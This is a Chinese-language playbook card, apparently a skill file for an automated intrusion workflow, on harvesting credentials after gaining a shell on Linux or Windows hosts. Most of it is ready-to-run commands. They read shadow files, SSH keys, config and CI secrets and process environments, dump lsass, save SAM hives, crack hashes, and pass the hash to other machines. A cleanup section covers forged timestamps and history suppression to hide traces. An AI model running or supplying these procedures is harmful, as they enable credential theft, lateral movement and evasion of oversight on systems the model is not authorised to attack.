---
name: host-credential-harvest
aliases: ["想找数据库密码", "翻config.php找账号", "lsass里把哈希抠出来", "机器上有哪些能用的密码"]
description: >-
  拿到任意主机权限后的凭证收割工序。触发：shell 到手、要往上爬、要找横向用的账号、
  看到 config.php / .env / lsass / SAM / NTDS 之类字样。产出：可用凭据清单（每条形如 类型+主机+账号+明文/哈希+能登录的证据）。
group: postexp
chain_stage: ⑪ 拿权后
absorbed:
  - credential-lateral §1–§2
  - post-exploit-linux 的凭据段
  - post-exploit-windows 的 lsass/SAM 段
  - linux-post-exploit
  - admin-credential-hunt（14 类凭据产地）
  - password-hash-scheme-recovery
  - archive-password-cracking
version: 1.0.0
---

# 主机凭证收割

## 一、触发信号

- 刚拿到 shell / webshell / RCE 回显，权限是 www-data、apache、iis、普通用户。
- 下一步要横向，但手上没有可复用的账号。
- 目标上出现了配置文件、容器、K8s、CI 目录、`.ssh`、`lsass`、`SAM`、`NTDS.dit` 任一痕迹。

## 二、判据（先说清什么算拿到）

| 级别 | 判定 | 记什么 |
|---|---|---|
| `cred-confirmed` | 拿明文/哈希，并用它**实际登录成功过一次**（ssh / mysql / 后台 / WinRM） | 主机 + 账号 + 明文 + 登录回显 |
| `cred-unverified` | 拿到明文/哈希，还没登录验证 | 只进台账，不进报告 |
| `cred-hint` | 只有用户名、只有加盐结构、只有连接串片段 | 记线索来源文件与行号 |
| `false-positive` | 口令字段是占位符（`xxxx`、`changeme`、`${DB_PASS}`）、指向已下线主机 | 记排除原因 |

硬门槛：**哈希必须能脱（知道算法与格式）或能直接 PtH，否则按 `cred-hint` 记**；配置文件里读到的口令先用一次只读查询验证（`mysql -e 'select 1'`、`redis-cli ping`），别直接改数据。

## 三、命令

### 3.1 Linux（先拿不确定的，再拿系统的）

```bash
# 身份与环境
id; whoami; hostname; uname -a; cat /etc/os-release
env | sort                                   # 环境变量里常带 DB_PASS、AWS_*
cat /proc/self/environ | tr '\0' '\n'

# 系统凭据
cat /etc/shadow 2>/dev/null                  # root 才有
sudo -l 2>/dev/null
find / -name "*.pem" -o -name "id_rsa" -o -name "id_ed25519" 2>/dev/null | head -50
ls -la /root/.ssh /home/*/.ssh 2>/dev/null; cat /root/.ssh/* 2>/dev/null
cat ~/.my.cnf ~/.pgpass ~/.netrc ~/.git-credentials ~/.docker/config.json 2>/dev/null

# 应用配置（按命中率排）
for d in /var/www /opt /app /srv /usr/local/tomcat/webapps /data; do
  grep -rIlE "password|passwd|secret|token|access_key|secret_key" "$d" 2>/dev/null | head -30
done
grep -rInE "(jdbc:|mysql://|redis://|mongodb://|smtp://)[^\"' ]+" /var/www /opt /app 2>/dev/null | head -20

# 其他进程的内存环境（读得到就是明文）
for p in /proc/[0-9]*/environ; do tr '\0' '\n' < "$p" 2>/dev/null | grep -iE "pass|token|key|secret" && echo "  <- $p"; done

# 容器与编排
docker ps 2>/dev/null; docker inspect $(docker ps -q) 2>/dev/null | grep -iE "pass|token|key"
cat ~/.kube/config 2>/dev/null; ls /var/run/secrets/kubernetes.io/serviceaccount/ 2>/dev/null

# CI / 运维
cat /var/lib/jenkins/credentials.xml 2>/dev/null; ls /var/lib/jenkins/jobs 2>/dev/null
cat ~/.bash_history ~/.mysql_history 2>/dev/null | grep -iE "pass|mysql -u|-p" | head -30
```

### 3.2 Windows

```powershell
whoami /priv; whoami /groups
# lsass（两种落地方式，先看 EDR 有没有拦）
procdump.exe -accepteula -ma lsass.exe C:\Windows\Temp\l.dmp
rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump (Get-Process lsass).Id C:\Windows\Temp\l.dmp full
# 本地 SAM / SECURITY / SYSTEM
reg save HKLM\SAM C:\Windows\Temp\sam.hiv & reg save HKLM\SYSTEM C:\Windows\Temp\sys.hiv & reg save HKLM\SECURITY C:\Windows\Temp\sec.hiv
# 已存凭据
cmdkey /list; vaultcmd /listcreds:"Windows Credentials"
dir C:\Users\<USER>\AppData\Roaming\Microsoft\Credentials
# 配置文件与 web.config 连接串
findstr /si /c:"connectionString" /c:"password" C:\inetpub\wwwroot\*.config
Get-ChildItem C:\ -Recurse -Include unattend.xml,unattend.txt,sysprep.inf -ErrorAction SilentlyContinue
```

### 3.3 哈希处理

```bash
# 识别
hash-identifier <HASH>                 # 或 haiti
# 按格式选模式（NTLM=1000 / NetNTLMv2=5600 / sha512crypt=1800 / bcrypt=3200 / MySQL4.1=300）
hashcat -m 1000 hashes.txt /usr/share/wordlists/rockyou.txt -r best64.rule
# 脱不出来就走 PtH，不要死磕字典
crackmapexec smb <CIDR> -u <user> -H <NTLM> --continue-on-success
impacket-psexec <DOMAIN>/<user>@<IP> -hashes :<NTLM>
```

## 四、升级路径

| 拿到什么 | 下一步 | 交给谁 |
|---|---|---|
| 同段内多台同口令 | 批量验证 + 标出管理员登录面 | `lateral-movement` |
| 数据库凭据 | 只读验证 → 导 schema → 评估全量导出 | `db-privesc` → `api-bulk-dump` |
| 云 AK/SK | `sts get-caller-identity` → 枚举权限 | `cloud-iam-privesc` |
| CI token | 看能不能改构建产物 | `ci-cd-supply-chain` |
| 域账号 | 先测锁定阈值，再喷洒 | `ad-domain-dominance` |
| 什么都脱不出来 | 转票据与中继（不靠明文） | `lateral-movement` 的 PtH/PttT 段 |

## 五、常见假阴性（这几条最容易误判）

1. **只读 `/etc/shadow` 不看 `/etc/passwd`**：有 shadow 权限时先确认哪些账号是 `/bin/bash`，不然脱出来一堆 nologin。
2. **配置文件里是环境变量引用**（`${DB_PASSWORD}`）：真正的值在容器 env 或 systemd unit 里，回去查 `/proc/*/environ` 与 `systemctl cat`。
3. **记忆口令不进 history**：`HISTCONTROL=ignorespace` 的环境里 history 是空的，别据此判定"没有口令"。
4. **Windows 上 32 位进程看 64 位 lsass 会失败**：换 `C:\Windows\Sysnative\` 路径或换 64 位工具。
5. **哈希脱不出来不等于没用**：NTLM 直接 PtH，Kerberos 票据直接 Pass-the-Ticket，先试再考虑破解。

## 六、留痕与清理

- 一律 `touch -r <同目录原文件>` 对齐落地文件的时间戳，`shred -u` 清临时件。
- `unset HISTFILE`、命令前加空格（`HISTCONTROL=ignorespace` 环境下不进历史）。
- `reg save` 出来的 hive 与 dmp 取完即删，不留 `C:\Windows\Temp`。
- 每条凭据落库时写清"来源文件/行号/验证命令/验证回显"，报告只收 `cred-confirmed`。

## 七、与相邻卡的分工

- `host-identity-boundary`：先判"我是谁、在容器还是宿主机、有没有 SeImpersonate"——**本卡的前置**。
- `lateral-movement`：只管用凭据打下一台，不负责找凭据。
- `db-privesc`：拿到数据库凭据之后怎么从 DB 到 OS。
- `ad-domain-dominance`：凭据落到域里之后怎么到域管。
